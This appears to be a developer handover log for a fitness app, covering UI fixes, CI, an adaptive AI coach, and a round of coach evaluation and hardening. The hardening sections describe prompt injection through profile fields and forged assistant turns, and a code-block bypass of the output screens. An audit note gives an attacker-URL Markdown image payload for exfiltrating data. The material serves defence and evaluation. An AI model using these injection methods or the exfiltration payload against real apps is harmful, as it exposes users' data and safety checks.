so the nav now sits below every overlay app-wide with no new tie to break. Put a
new overlay at `z-50` (or the existing `z-[100]`/`z-[200]` for level-up) and it
works regardless of where it renders. Raise the nav back into the overlay range
and every bottom sheet in the app silently breaks again.

Bottom sheets also had no safe-area padding, so on a notched phone the action
row sat under the home indicator. They now use
`calc(1.5rem + env(safe-area-inset-bottom))`, the idiom already used by
`ScreenHeader` and `ActionSheet`.

**Verify layering by hit test, not by eye.** `document.elementFromPoint` at a
control's centre says what would actually receive the tap; a screenshot only
shows that something looks clipped. That is what caught the stolen tap.

**Strava is now "Soon"** in both places it was offered (`Onboarding.jsx` and
`AvatarScreen.jsx`). The OAuth path, the `strava-auth` Edge Function and the
`/strava-callback` route are deliberately left intact — re-enabling is a
one-word `comingSoon` flag change in the two `HEALTH_APPS` tables.

One wrinkle worth not re-discovering: **`comingSoon` and `isConnected` stopped
being mutually exclusive.** They were, while "coming soon" only ever described
something that had never shipped. Strava *had* shipped, so an account can hold a
real token and be gated at the same time. Left naive, that row renders dimmed,
`disabled` and badged SOON while also saying "Connected" — with no way to
disconnect, and the Connect tab is the app's only revoke path. So
`handleConnect` checks disconnect *before* the gate, and the row renders as
gated only when `!isConnected`. Owner-confirmed behaviour: starting a new
connection is blocked, ending an existing one never is.

## Phase 12: Ignition redesign (shipped 2026-09-24, verified live)

Merged at the owner's instruction once CI was green: app PR #2 (merge commit
`bc81faf`) and site PR #1 (`d07de76`). Both production deployments reported
success and were checked on a cache-missed request (charcoal `theme-color`,
the new hero avatar served as `image/webp`). Each repo's redesign is one
merge commit, so `git revert -m 1 <sha>` rolls it back (see
`docs/IGNITION_ROLLOUT.md`).

**CI was red on main from 2026-08-25 until this merge, and it was not a test
problem.** The e2e job built the app without `VITE_SUPABASE_URL` /
`VITE_SUPABASE_ANON_KEY`; `src/api/supabase.js` calls `createClient()` at
import time, so the bundle threw on load and 61 page tests failed on every
run. The two public client values are now repo secrets
(`gh secret list --repo muhammet-tm/gamefit-app`) passed to the e2e step in
`ci.yml`. The first fully green run was the Ignition PR's (Chromium 49 passed,
WebKit 48 passed; the rest are the credential-gated journeys, which skip
because `E2E_EMAIL` / `E2E_PASSWORD` are still unset). If e2e goes red across
the board again, check those secrets before the tests.

What changed beyond the tokens:

- About 250 inline colors bypassed the tokens. Navy neutrals were mapped
  one-for-one to charcoal *literals* (so always-dark screens such as
  Onboarding and Splash stay always-dark); old ember became the new orange.
  Avatar art, the brand mark and third-party brand colors were excluded.
- `XPRing.jsx` is new: the avatar inside a red-to-orange XP ring on Home. Its
  resting arc is the real value and the CSS animation only draws it in, so a
  blocked or reduced-motion render is still correct. `XPMeter.jsx` had no
  callers left and was removed.
- Workout complete: gold count-up beside the avatar, and a rank bar where only
  the segment just earned grows. It relies on `addWorkout` having already
  added the XP to `user.total_xp` optimistically (and rolled it back on
  failure). The count-up now honours reduced motion.
- Leaderboard: avatars on podium blocks (capped at 124px wide, so a sparse
  board does not stretch one block across the screen); your row in orange.
- Coach G: your bubbles use the action gradient; the old "Generate Plan"
  button put white on gold at ~1.9:1.
- `scripts/check-avatar-contrast.mjs` now tests the charcoal and light
  Ignition grounds; it passes (closest class pair dE 34.0 dark, 27.3 light).
- **Husky recolor (owner chose option B of three mockups on the design
  canvas).** `src/lib/brand.js` is still the only definition: fur `#FF6B00`,
  line `#141416`, frame `#1E1E21`, lens unchanged. Two keys were renamed so
  the names stop lying: `BRAND.navy` is now `BRAND.ground`, and the wordmark
  glyph tone `gold` is now `accent` (FIT is orange on dark and `#B13A09`, the
  text-safe `--gf-ember-text`, on light; `Logo.jsx` reads
  `var(--gf-ember-text)`). `generate-brand-assets.mjs` rebuilt `brand/`,
  favicons, PWA icons, the OG image and `resources/`; the native icons and
  splash were regenerated with `npx @capacitor/assets@3 generate` and
  `#141416` on all four background flags, with its two side effects reverted
  as in commit 4c91c80. `capacitor.config.ts` now uses charcoal. The site's
  `Logo.astro` transcribes the same paths and colors. The Hub71 deck still
  carries the gold mark and is the owner's to update.

### Screenshots and signed-in checks

Headless Chromium never passes the real Turnstile challenge, and the login
page never reaches network idle (the captcha iframe holds a request open).
Both screenshot scripts (`scripts/store-screenshots.mjs` here,
`gamefit-web/scripts/capture-screens.mjs`) now load `/login` with
`domcontentloaded` and wait for `[data-token-ready="true"]`. Run them against
a local build made with the always-pass key, served by the `gamefit-preview`
launch config:

```bash
VITE_TURNSTILE_SITE_KEY=1x00000000000000000000AA npm run build
```

This works only while Turnstile enforcement is off in Supabase. To render the
workout-complete screen without writing to the live leaderboard, intercept
`**/rest/v1/rpc/log_workout` in Chromium and fulfill it with a stub, and
assert the stub was hit exactly once before trusting the screenshot.

## Phase 13: adaptive coach loop (deployed 2026-11-15; live check outstanding)

**Status on 2026-11-15: steps 1 to 3 below are done.** The branch is merged,
`coach_feedback` exists on the live database (an anonymous read returns
`42501` permission denied, not `PGRST205` not found), and the owner deployed
`coach-g` (version 37) on 2026-11-15. Step 4, the live check with a "Too Hard"
rating, has not been run.

**Why.** The published paper says Coach G has an adaptive feedback loop: the
user rates a plan or answer as too easy, just right or too hard, and later
coaching adapts. The code did not do that. `Coach.jsx` kept the rating in React
state and discarded it, and the `coach-g` system prompt held profile fields
only (no workout history, no ratings). This phase stores the rating and feeds
it, with recent workouts, back into the prompt.

What was added:

- **Table `public.coach_feedback`**
  (`supabase/migrations/20261111120001_coach_feedback.sql`): `id`, `user_id`
  (cascades from `profiles`, so account deletion still removes everything),
  `request_type` (`plan` / `chat` / `nutrition`), `rating` (`too_easy` /
  `just_right` / `too_hard`), `created_at`. RLS on. A signed-in user can read
  and insert only their own rows and cannot update or delete them.
- **`supabase/functions/_shared/adaptation.ts`**: a pure function,
  `buildAdaptationContext(ratings, workouts, now)`, that returns a block of at
  most 8 lines (hard cap 12) for the system prompt, or `''` when there is no
  data. No Deno, network or clock access, which is why it can be unit tested.
- **`coach-g`** reads the user's last 5 ratings (30 days) and their workouts
  (14 days) with the service client, filtered by the id from the verified JWT,
  and appends the block right after the profile context. It does this for
  `plan`, `nutrition` and `chat`, not for `meal_analysis`.
- **`Coach.jsx`** now stores a rating when the user taps one, through
  `saveCoachFeedback()` in `src/api/supabase.js`.
- **`/privacy`** says that a summary of recent workouts and the difficulty
  ratings go to Anthropic. The "DRAFT, pending legal review" banner is
  untouched. The "Last updated" date was changed to 11 November 2026; adjust
  it if the release date differs.
- **`npm run test:unit`** (14 tests on Node's own test runner), also wired into
  `npm run verify` and the CI "Lint, guards and build" job.

**The adaptation rule** looks at the three most recent ratings from the last
30 days, newest first:

| Situation | Instruction given to the model |
|---|---|
| Latest is `too_hard`, or two of the three are | Reduce volume or intensity by about 10 to 20 percent, offer easier alternatives |
| Latest is `too_easy` and none of the three is `too_hard` | Progress load or volume by about 5 to 10 percent |
| Latest is `too_easy` but one of the three is `too_hard` (mixed) | No change |
| Latest is `just_right` | Keep the load, vary the exercises |
| No ratings in 30 days | No rating-based change |

**Superseded on 2026-11-29:** the rule now also reads the 14-day workout
record. The current table is in the Phase 20 section below and in the header
of `supabase/functions/_shared/adaptation.ts`.

It is asymmetric on purpose. One "too hard" is enough to ease off, while
progressing needs a clean recent record, because overshooting on the hard side
is the mistake that hurts people. The block also ends with a line saying the
safety rules and stated injuries take priority over the adaptation.

The workout summary uses four real columns of `public.workouts`:
`exercise_type`, `duration_min`, `intensity_level`, `created_at`. **`notes` is
never read or sent**, because it is free text.

**It fails open.** If either read fails (migration not applied, a missing
grant, a slow database), `coach-g` logs one line, `adaptation context
skipped`, with the table name and error code only, and answers without the
block. There is a 3 second budget on the two reads. The prompt sent in that
case is byte-identical to the one `main` sends today. The reads happen after
validation and after the credit is reserved, so a refused request reads
nothing. Validation, entitlement, credit reservation and refund are unchanged.

Five things that are easy to get wrong here:

1. **The client sends only `request_type` and `rating`.** The database fills in
   `user_id` (from the login) and `created_at`, and the insert grant covers only
   those two columns. Adding `user_id` to the insert in `saveCoachFeedback`
   makes every save fail with `42501`. This is deliberate: a rating cannot be
   dated into the future to outrank newer ones.
2. **The migration states its grants in full** (`revoke all`, then
   `grant select`, `grant insert (request_type, rating)`, and `grant all` to
   `service_role`). The older migrations rely on new tables arriving fully
   granted and then revoke. `supabase/config.toml` documents that Supabase is
   moving to "new tables are not exposed unless granted", so this file is
   written to be correct under both. Follow this pattern for any new table.
3. **`sanitizeForPrompt` moved to `_shared/sanitize.ts`** and `helpers.ts`
   re-exports it. `helpers.ts` imports `npm:@supabase/supabase-js`, which Node
   cannot load, so the unit test could not have used the real sanitizer
   otherwise. Keep `sanitize.ts` free of Deno imports.
4. **`playwright.config.js` ignores `tests/unit/`.** Playwright's default
   pattern matches `*.test.ts`. Without the ignore it imports the file and the
   unit tests run inside the e2e process on every run.
5. **An error message in the plan card is not rateable.** The card shows
   failures as well as plans. The rating row used to appear under both; it is
   now hidden for failures, because a stored rating steers later coaching.

What the sanitizer does and does not do: it strips markup and punctuation and
the module then flattens the value to one line of at most 24 characters. It
does not remove ordinary words. In practice `exercise_type` can only hold one
of the 11 values `log_workout` accepts, so this is defence in depth.

Known limits: there is no cap on how many ratings one account can insert (the
same is true of `meal_logs`), and nutrition plans have no rating buttons yet,
so `request_type = 'nutrition'` is accepted by the table but never written.

How this was checked, and what was not:

- `npm run lint`, `npm run check:emoji`, `npm run test:unit` (14 of 14) and
  `npm run build` pass.
- The migration was applied to an in-process Postgres (PGlite, PostgreSQL 18)
  with stand-in `anon` / `authenticated` / `service_role` roles, under both
  grant regimes: 17 of 17 checks each (own-row insert and read, no `user_id`
  or `created_at` from the client, no update or delete, nothing for `anon`,
  service-role read, cascade on account deletion). **It has not been run
  against Supabase.**
- The real `coach-g/index.ts` was run under Node with the Supabase client,
  Stripe and the Anthropic call faked: 34 of 34 checks, including the three
  failure modes and the byte-identical prompt. **Deno is not installed on this
  machine, so `deno check` was not run.** A `tsc` pass with shims for the Deno
  globals reports one error, on a line that is unchanged from `main`
  (implicit `any` in the chat `.filter`).
- The Coach screen was driven in headless Chromium against the production
  build with every backend call stubbed: 13 of 13 checks (the insert body, the
  optimistic UI when the save fails, the unrateable error card).
- **Not run: the Playwright e2e suite, and anything against the live
  database, the live function or the real model.** Whether Claude Haiku
  follows the instruction well is untested.

**Owner steps to deploy, in this order** (each is safe on its own because the
function fails open and a failed save is silent):

1. Apply the migration. Run `npx supabase db push --dry-run` first. It must
   list only `20261111120001_coach_feedback.sql`. If it lists older files,
   stop, and paste that one file into the Supabase SQL editor instead. Then
   run `npx supabase db push`.
2. Deploy the function: `npx supabase functions deploy coach-g`.
3. Merge `feat/adaptive-coach-loop` into `main` (`--no-ff`) and push. Vercel
   deploys the frontend.
4. Check on the live app: generate a plan, tap "Too Hard", and confirm one row
   appears in `coach_feedback` in the Supabase table editor. Generate another
   plan and read it for lighter volume or easier alternatives. Then open the
   `coach-g` logs and confirm there is no `adaptation context skipped` line.

Decisions left to the owner: whether this privacy change counts as "material"
(the policy promises an in-app notice for those), and whether the privacy page
should also list gender, which `coach-g` has always sent to Anthropic but the
page does not name.

## Coach evaluation harness (branch `eval/coach-evaluations`, 2026-11-28; merged to `main` in `520dea2`)

`eval/` holds four offline evaluations of the coach for the Springer chapter:
adaptability, safety, prompt injection and meal-analysis accuracy.
`eval/README.md` is the reference (commands, cost, limits). It was built
without an API key; the paid runs are one command each. Paid runs have been
made since (the baseline on `5ca4a96`, the re-run on `565caba`, and the
held-out set on the coach code of `d1de16b`); their logs are in the chapter
folder's `_build/eval_results`, not in this repository (`eval/results/` is
ignored by git).

What changed in production code, and only this:

- **The prompts moved to `supabase/functions/_shared/coach-prompt.ts`**, a pure
  module (no Deno, network or clock), because `coach-g/index.ts` starts a
  server on import and nothing else could build its prompts. `index.ts` keeps
  the I/O and calls it. No prompt string and no behaviour changed.
- **`tests/unit/coach-prompt.test.ts` is the proof, and it is in
  `npm run test:unit`.** It runs the real handler under Node (Supabase, Stripe
  and Anthropic faked through a module resolve hook, the source untouched)
  through 60 scenarios and compares the HTTP answer, the bytes of the Anthropic
  request, the database calls and the log lines with
  `tests/unit/fixtures/coach-g-baseline.json`, recorded from `9f93782` out of
  git objects. **To change a prompt on purpose:** commit the change, set
  `BASELINE_COMMIT` in `tests/unit/record-coach-g-baseline.mjs` to that commit,
  and run it with `--write`. Never edit the fixture by hand.
- Merging this branch redeploys `coach-g` (see "Edge Functions deploy on every
  push to main"). The deployed prompt bytes do not change.

Things that are easy to get wrong:

1. **The harness has no prompt text of its own.** `eval/lib/production.ts`
   imports the module above; `eval/tests/fidelity.test.ts` requires its request
   bodies to equal the handler's as strings. If you add a field to the request
   in `index.ts`, that test fails until the replica follows.
2. **A paid run needs `--yes` and a key** (`ANTHROPIC_API_KEY` or the
   git-ignored `eval/.env`). `--dry-run` writes every request and calls
   nothing. Never print the key; the harness does not log it.
3. **`eval/results/` and `eval/data/` are git-ignored.** Results are study
   data, like `retention-exports/`. The Nutrition5k sample (100 dishes, 41 MB)
   is pinned by `eval/meal/sample.lock.json`, which is committed.
4. **Rubrics are frozen before a run.** `eval/*/rubric.md` are sent to the
   judge verbatim. Editing one after results exist changes what was measured.
5. **A node `.ts` file under `node_modules` loads as CommonJS**, where the
   `npm:` resolve hook does not apply. The baseline recorder writes its
   scratch tree to the OS temp folder for that reason.

Found while building it, not fixed (outside the task; `src/` was off-limits):

- `CoachMarkdown.jsx` renders a Markdown image as an `<img>` with a remote
  address. On the web the enforcing CSP (`img-src`) blocks the request. The
  native shells load local files and get no CSP header, so there an injected
  `![x](https://attacker/?data)` would be fetched. A one-line `img` override in
  the components map closes it. `eval/tests/design-facts.test.ts` asserts the
  current behaviour and must be updated with the fix.
- `coach-g` trusts the roles in the chat history the client sends, so a client
  can forge earlier "assistant" turns. Whether that matters is what the
  injection evaluation measures.
- Plans are capped at 1,024 output tokens. Whether five-day plans get cut off
  is unknown until the first run; the adaptability report counts it.

## Coach hardening (branch `fix/coach-hardening`, 2026-11-28 and 29; merged to `main` in `520dea2`)

Built on top of the evaluation harness branch (PR #10) and must merge after it.
**A merge to `main` redeploys `coach-g`**, and this branch changes what the coach
sends and returns, so merge it deliberately. Nothing here was checked against the
live API or the hosted project: no key was used.

Where it came from: the baseline evaluation (run on `5ca4a96`, harness version 1)
and the source audit of 15 November. Baseline headline numbers, for the record:
safety rules 69.0% of 126 responses; calorie floor 66.7% (41.7% when asked
indirectly); under-18 16.7%; injuries 60.0%; disordered eating 16.7%; disclaimer
missing in 17 of 138 (all cut off by the token limit); injection 9.0% overall,
19.7% through profile and form fields; 59 of 300 meal answers not valid JSON.

**The rule that organises all of it: the model's answer is not the answer.**
`coach-g` now finishes every coaching answer in code before it leaves
(`supabase/functions/_shared/coach-guard.ts`), and the evaluation harness imports
that same code, so it scores what a user would receive.

### What is enforced in code, and what still depends on the model

| Rule | Enforced in code | Still up to the model |
|---|---|---|
| Disclaimer | Appended by the server to every coaching answer, once. The model is told NOT to write it | Nothing |
| Calorie floor (1,400 kcal/day) | Screen on the answer, one retry with a correction, then a fixed safe text | Refusing well in the first place; anything the screen's patterns miss |
| Under 18 | Prompt section chosen from the stored age; a parent/guardian/school-coach sentence always appended; screens for a deficit, a weight-loss target, a supplement, maximal-lift testing | Moderate loads in general; tone |
| BMI under 18.5 | Prompt section chosen from the stored BMI; screen for a deficit or weight-loss target | The rest |
| Reward claims (XP, coins, Premium...) | Screen, one retry, then the claiming sentences are cut and a correction note added | Not claiming in ways the patterns miss |
| Injuries | Since the second round (below): the region and its excluded movements in the prompt, a screen, one retry, a fixed reply, and a clearance sentence on every answer | Load, range, technique, unknown exercise names, an injury the server cannot place |
| Disordered eating | Nothing, except the low-BMI branch above | Everything (explicit prompt rule only) |
| Diagnosis, dosing, staying on topic | Nothing | Everything |
| Forged coach turns | Dropped before the model sees them | Nothing |
| Images and links in an answer | Never loaded, never clickable (client) | Nothing |
| Meal answer format | JSON schema enforced by the API; tolerant parser; seven-field card; "notes" screened | The numbers themselves |

The screens are pattern checks. They were written from the rules, then run over
the 339 baseline answers as a check: they fired on all 8 answers the judge failed
for the calorie floor, on all 12 judged reward claims, and on one benign control
(a meal plan that really did total 1,350 kcal). That is an in-sample check, not a
measurement. The measurement is the repeat of the paid runs.

A screen that fires costs **one extra model call** for that answer. That is real
money on the Anthropic bill and it is not in the cost estimates.

### History tags (who wrote this turn?)

The chat is stateless: the browser sends the conversation back each time. The
server used to believe the roles it was told. Now a turn counts as the coach's
only with a tag the server issued (`_shared/history-tag.ts`):

```
key = HMAC-SHA256(key: SUPABASE_SERVICE_ROLE_KEY, message: "gamefit/coach-g/history-tag/v1")
tag = base64url(HMAC-SHA256(key, "v1\n" + user id + "\n" + answer text))
```

`coach-g` returns `{ reply, tag }` for chat; the screens keep `tag` with the turn
and `toCoachHistory()` in `src/lib/coach.js` sends it back. A coach turn without
a valid tag is **dropped**, not relabelled. Things to keep true:

- The tag covers the text **exactly as returned** (after the disclaimer). Change
  one character on the client (trim it, re-wrap it) and the turn is dropped.
- The user id comes from the JWT, never the body.
- No secret means no key: no tag issued, none accepted (fails closed).
- **Rotating the service role key invalidates every tag.** Nothing breaks: open
  conversations lose the coach's earlier turns and carry on.
- Turns the app wrote itself (the greeting, error bubbles) are marked `local`
  and never sent.

What a user who controls the client **can** still do: replay any answer they once
received, in any order, in any conversation, forever (a tag has no conversation,
position or expiry); leave turns out; write anything in their own turns. What
they **cannot** do: invent or alter a coach turn, or use one from another account.

### Things that are easy to get wrong

1. **`sanitizeForPrompt` now returns one line.** Line breaks and control
   characters become a single space. Do not use it for multi-line text. Chat
   text uses `stripControlChars`, which keeps newline and tab.
2. **Data blocks.** Profile fields live between `<user_data>` tags and form
   fields between `<form_data>` tags, after the rules. The sanitizer strips `<`
   and `>`, which is what stops a field closing its block. A new field that
   reaches a prompt goes inside a block and through the sanitizer.
3. **The meal request is a different request.** Its own system prompt, no
   profile, and `output_config` with a JSON schema. If the API answers 400,
   `coach-g` sends it once more without the schema. The schema uses only what
   structured outputs support (no `minimum`, no `maxLength`).
4. **Meal photo path.** `ownMealPhotoPath` accepts exactly
   `<user id>/<letters, digits, dot, underscore, hyphen>`, no `..`. The client
   names uploads to fit (`NutritionTab.jsx`). Change one and check the other.
5. **PKCE is native-only**, decided in `src/api/supabase-options.js`. On the web
   it would break confirmation and reset links opened in another browser.
6. **One Markdown renderer.** `CoachMarkdown.jsx` is the only file that imports
   `react-markdown`; a design fact fails if a second one appears. `AvatarCoach`
   used to have its own, with clickable links and live images.
7. **Two recordings.** `coach-g-baseline.json` is `9f93782` and is history: do
   not re-record it. `coach-g-hardened.json` is the current pipeline. To change a
   prompt on purpose: commit, set `HARDENED_COMMIT` in
   `tests/unit/record-coach-g-baseline.mjs` to that commit, run it with
   `--hardened --write`, commit the fixture.
8. **`tests/authed.spec.js` records nothing** (`test.use({ trace: 'off', ... })`),
   and since the second round it runs in a CI job of its own that uploads no
   report. Turning the trace off was not enough: the report itself names typed
   values.
   It types a password and the repository is public.
9. **Service worker cache is `gamefit-v2`** and stores only successful non-HTML
   responses under `/assets/`.

### Second round (2026-11-29): after the re-run on `565caba`

The paid re-run with harness version 2 gave: safety rules 87.3% (was 69.0%),
calorie floor 100%, under-18 83.3%, disordered eating 83.3%, injection 0 of 201
(was 18), meal parse failures 2 of 300 (was 62). One rule got worse: **stated
injuries, 60.0% to 33.3% of 15 answers.**

**Why R4 fell: the sample cannot say.** Nine passes against five out of 15 is
not a reliable difference (Fisher exact, two-sided, p = 0.27). What the logs do
show: the disc scenario went from 2 of 3 to 0 of 3 (all three hardened plans
prescribed bent-over barbell rows while saying they left forward bending out),
and the shoulder chat went from 3 of 3 to 1 of 3, where one of the two new
failures was judged on advice ("heavy squats, deadlifts") that a baseline answer
also gave and passed. All nine baseline plans were cut off at 1,024 tokens, so
the judge saw less of each. Do not write that the hardened prompt made injuries
worse; write that the prompt rule alone did not fix it.

**Injuries are now screened** (`supabase/functions/_shared/injury.ts`). It is
not medical software and its header says so. A short table maps eight body
regions to movement patterns:

| Region | Excluded until cleared | Basis |
|---|---|---|
| Knee | jumping, plyometrics, running, sprinting; deep loaded knee bending; machine knee extension; if acute, heavy barbell squats and deadlifts | ACL rehabilitation guidelines, widened to any knee injury as a cautious default |
| Lower back | loaded forward bending (sit-ups, crunches, twists); heavy spinal loading and unsupported bent-over lifting (deadlifts, good mornings, bent-over and barbell rows, barbell squats, cleans, snatches, swings) | McGill's spine-sparing principles; the exercise list is a cautious default |
| Shoulder | overhead pressing and lifting; hanging and pulling to an overhead bar; dips, upright rows, behind-the-neck work; if acute, bench press and push-ups | cautious default |
| Wrist or hand | weight on the palm (push-ups, dips, handstands); barbell lifts that bend the wrist back; heavy gripping (deadlifts, carries, pull-ups, barbell rows) | cautious default |
| Elbow | heavy gripping and hanging; loaded elbow bending and straightening | cautious default |
| Ankle, foot, lower leg | jumping, plyometrics, running, sprinting; if acute, heavy barbell squats and deadlifts | cautious default |
| Hip or groin | impact; deep loaded hip bending; if acute, heavy barbell squats and deadlifts | cautious default |
| Neck | loading through the head or neck; a bar across or behind the neck, upright rows, heavy shrugs | cautious default |

"Acute" means the text says surgery, a tear, a break, a dislocation, or
something recent. The region is read from the plan form's injury field, or from
the user's own chat turns (never a coach turn), where a body part counts only if
the same sentence has an injury word or names a diagnosis. Then: the region and
its exclusions go into the system prompt in the server's words; the answer is
screened for an excluded exercise that is prescribed and not left out; one
retry names the region and the exercises; a second hit gives a fixed reply with
general principles. Every answer to a user who stated any injury ends with a
fixed sentence about a physiotherapist or doctor. An injury the server cannot
place gets a cautious generic prompt section and that sentence, and no screen.

What stays with the model for injuries: load, range of motion, technique, an
exercise under a name the table does not know, an injury described in words it
does not know, and everything about an injury the server could not place.

Exercises that are in the table **because they were seen failing in the re-run**
(each is an instance of a general pattern, but would not have been listed
otherwise): pull-ups and chin-ups for the shoulder; deadlifts and barbell rows
under "heavy gripping" for the wrist; bent-over rows for the lower back; and
the whole "if acute, heavy barbell squats and deadlifts" rule for knee, ankle
and hip. Deliberately **not** added although the judge failed them: squats and
deadlifts for a shoulder injury, Bulgarian split squats for a knee, dumbbell
presses for a wrist. The repeat run of R4 is partly in-sample for that reason.

**Plans may be longer.** `max_tokens` is 2,048 for plan and nutrition requests
and stays 1,024 for chat and meal photos (`maxTokensFor`). In the baseline 131
of 198 plans were cut off; the ones that finished used 699 to 1,022 tokens,
which says the limit was too low but not how long a plan wants to be. Cost:
output is billed as used, so a plan that needed the room costs up to 1,024
more output tokens, about half a US cent.

**Meal refunds are bounded.** A meal photo the model answers unusably is still
not charged, but only three times per user per Dubai day
(`consume_meal_refund`, **migration `20261129120001_meal_refund_limit.sql`,
which the owner must apply**). After that the failure keeps its credit and
counts toward the daily ceiling of 30. The user sees the same message. If the
function is missing, `coach-g` refunds as before and logs one line, so the
function and the migration can be deployed in either order. The count lives in
its own table because the retention figures read every row of
`ai_request_logs` as coach activity. A negative number in a meal card becomes
zero.

**The CI report cannot hold the QA password.** Playwright writes a typed value
into the report as a step title, whatever the trace settings. The `e2e` job,
which uploads its report on failure, no longer receives `E2E_EMAIL` or
`E2E_PASSWORD`. A new job `e2e-signed-in` runs `tests/authed.spec.js` alone
with the credentials, `--reporter=list,github`, and no upload step. A unit test
fails if a job ever has both credentials and an upload.

**The closing lines are exact.** The disclaimer, the under-18 sentence and the
injury sentence are each appended as the server's own sentence, once, in that
order, whatever the answer already says. Before this, an answer that contained
the word "parent" or the disclaimer's text anywhere (a link definition, a quoted
sentence) went out without them. Text inside a code block is now screened too:
the app shows it, and "put it in a code block" used to skip every screen.

**Limits that remain, and should be stated wherever the screens are described:**

- The screens read English only. An answer in Arabic, Russian or Turkmen
  passes every screen unread. The closing lines are still appended.
  (Narrowed in Phase 22: the reward-claim and injury screens now read Arabic
  and Russian too; the rest is still English only.)
- They are patterns. A first word such as "No problem, ..." can make a sentence
  read as a refusal to them. They lower the rate; they do not make a bad answer
  impossible.
- A user can trip a screen on purpose and make one request cost two model
  calls. The retry is not counted against the allowance; the worst case is
  twice the daily ceiling.
- Age and BMI are fields the account owner can edit, and a missing age is
  treated as adult. Those branches protect a user who told the truth.
  Until 13 December 2026 onboarding also saved age 22, 70 kg and 170 cm for
  anyone who tapped NEXT past those steps (a Google sign-in gives no age), so
  the branches could not fire for them. Phase 29 makes the three answers
  required; accounts onboarded before it may still hold those values.
- `supabase/config.toml` now has `enable_confirmations = true`, but it is the
  local template. The hosted "Confirm email" setting is what matters, and
  friend invites depend on it (`LAUNCH_CHECKLIST.md`).

Requests that changed against `565caba`, by call id: safety 36 of 138 (27 by
the plan limit, of which 9 also gained an injury section; 9 chat requests
gained one); injection 96 of 201 (66 by the plan limit, 18 of them also the
generic injury section; the 30 photo requests by one sentence); meal 300 of
300 (the same sentence); adaptability 198 of 198 (the plan limit). The way
every answer is finished also changed, so repeat all four.

### Before comparing "before" and "after"

Every request of all four evaluations changed, so all four paid runs must be
repeated with harness version 2. Some figures improve by construction (the
disclaimer, rendered links and images, forged turns) and should be reported as
properties of the system, next to the figures for the model's own text, which
every summary now prints. The rubrics still quote the old prompt; they were left
alone on purpose so both runs are graded by the same criteria. Details:
`eval/README.md`, "Baseline and hardened pipelines".

## Dependencies: November 2026 advisories and zod 4 (merged 2026-11-11, PR #5)

`npm audit` is a dated fact, not a property of the code: it was clean on
25 September and showed 11 advisories on 11 November with no commit in
between. PR #5 cleared them. If CI's audit job goes red on an untouched
branch, this is the first thing to check.

- The four `@capacitor/*` packages moved 8.4.2 to 8.4.3 together.
  `@capacitor/cli` stays pinned exactly. A plain `npm audit fix` wanted to move
  android, ios and core to 8.6.0 while the CLI stayed behind, so bump the four
  by hand, then run the fix.
- **zod is on version 4** (the only fix for GHSA-mrhx-c7xc-m3w5).
  `src/lib/validation.js` is its only importer. Three things there are
  deliberate: `error` replaces `invalid_type_error`; whole-number checks use
  `.refine(Number.isInteger, msg)` because zod 4's `.int()` also rejects
  integers beyond 2^53 with its own message; and `z.config({ jitless: true })`
  stops zod probing for `eval`, which the app's CSP would report as a
  violation (the e2e suite cannot see that, because `vite preview` sends no
  CSP header).
- `npm run check:validation` replays 137 recorded inputs and asserts pass or
  fail, the parsed value and the exact message. 18 of them changed wording
  between zod 3 and 4 (inputs no form sends: `null`, `undefined`, a
  non-object, `Infinity`); the script keeps the old sentence beside the new
  one (`node scripts/check-validation.mjs --list`). The owner accepted those
  18 on 11 November 2026.
- **Still open:** `ios/App/CapApp-SPM/Package.swift` pins the Capacitor
  runtime at exactly 8.4.2, which the advisory covers. `npx cap sync` before
  the next iOS build rewrites it; npm audit cannot see that file.

## Phase 14: the athlete cast replaces the drawn avatar (2026-11-14)

The owner judged the RPG framing childish ("warriors, etc.") and the drawn SVG
rig as not looking like real people. Between 11 and 14 November he approved one
AI concept image as the target look and chose a cast of ten preset athletes,
four images each. The images were generated with Seedream 5.0 Flash on
Higgsfield (its terms of 23 October 2026, section 4.4: the user owns outputs
and commercial use is not restricted). The approved image, the full-size
sources and the generation pipeline live outside this repo, in the owner's
`Studying materials\GameFit - Chapter book extension\Design directions`.

- **`src/components/avatar/athletes.js` is the only definition of the cast:**
  ten people, two per discipline (one man, one woman), each with relaxed,
  celebrate, elite and rest images. It has no Vite aliases so Node can import it.
- **Stored data did not change shape.** `avatar_config` stays v3 and gains
  one optional key, `athlete`. A profile without it shows the athlete matching
  its stored class and body (`athleteForConfig`), so no existing user changes
  discipline. A valid `athlete` pins `class` and `body` in `normalizeAvatarConfig`,
  so the two can never disagree. `tests/unit/athletes.test.ts` pins all ten
  legacy pairs.
- **Labels only, keys untouched.** Classes read Lifter (warrior), Runner
  (archer), Fighter (ninja), Gymnast (knight), Yogi (mage). Ranks read Beginner,
  Novice, Intermediate, Advanced, Elite; the tier colours still follow the
  metals. The marketing site's copy still says Bronze to Apex (separate repo).
- **`public/athletes/` is generated:** `node scripts/build-athlete-assets.mjs
  <sourceDir>` writes 130 webp files (each pose at 240, 480 and 720 wide, plus
  a face crop), about 1.6 MB. It needs ffmpeg; the build does not. Re-run it,
  never hand-edit, if a source image changes. The unit test fails if any path
  the app can request is missing.
- **`<AthleteAvatar>` has three framings.** `portrait` is a 2:3 card: the
  images carry their own charcoal stage, so they are framed, not cut out
  (chroma keying fails because several kits are as dark as the background).
  `bust` is a circle from head to waist, used inside Home's XP ring, where a
  rectangle would poke through the ring. `face` is a round crop for widths
  under 64px (leaderboard rows, coach header). Tier colours the frame; tier 5
  wears the elite kit.
- **Which picture shows:** a moment wins (workout complete, level-up:
  celebrate), then the elite rank (elite kit), then a rest day (weekly target
  met and nothing logged today: rest clothes), else relaxed. Reaching Elite on
  a level-up shows the elite kit instead of the celebration.
- **The tap reaction clears on a timer**, for the same reduced-motion reason
  as phase 6. The browser pane throttles CSS transitions, so check the
  overlay's inline `opacity` there, not the computed value.
- Onboarding step 1 is now "Choose your athlete" (the gender picked on step 0
  only orders the list) and step 8 is "Meet <name>"; the skin and hair
  controls are gone. The Avatar tab's customiser became a ten-person picker,
  and the evolution path became a rank path plus an elite-kit preview.
- `/avatar-gallery` (dev only) gained an athlete bench with every framing.
  The SVG rig, its palettes and `check:avatar` stay in the repo; the gallery is
  now their only consumer.
- `store-assets/` was regenerated against a local dev server with the
  always-pass Turnstile key (phase 12's method; here the key sat in an
  untracked `.env.development.local` instead of a build-time variable).
  The workout-complete and level-up pictures were not captured signed in;
  the athlete bench and the onboarding reveal cover the celebrate image.
- The fantasy accessory shop was replaced by the Kit Bag (phase 15).

## Phase 15: the Kit Bag (migration applied and merged 2026-11-15)

Real sports gear replaces the fantasy accessories, in three slots with one
item equipped per slot: **floor** (kettlebell, boxing gloves, water bottle,
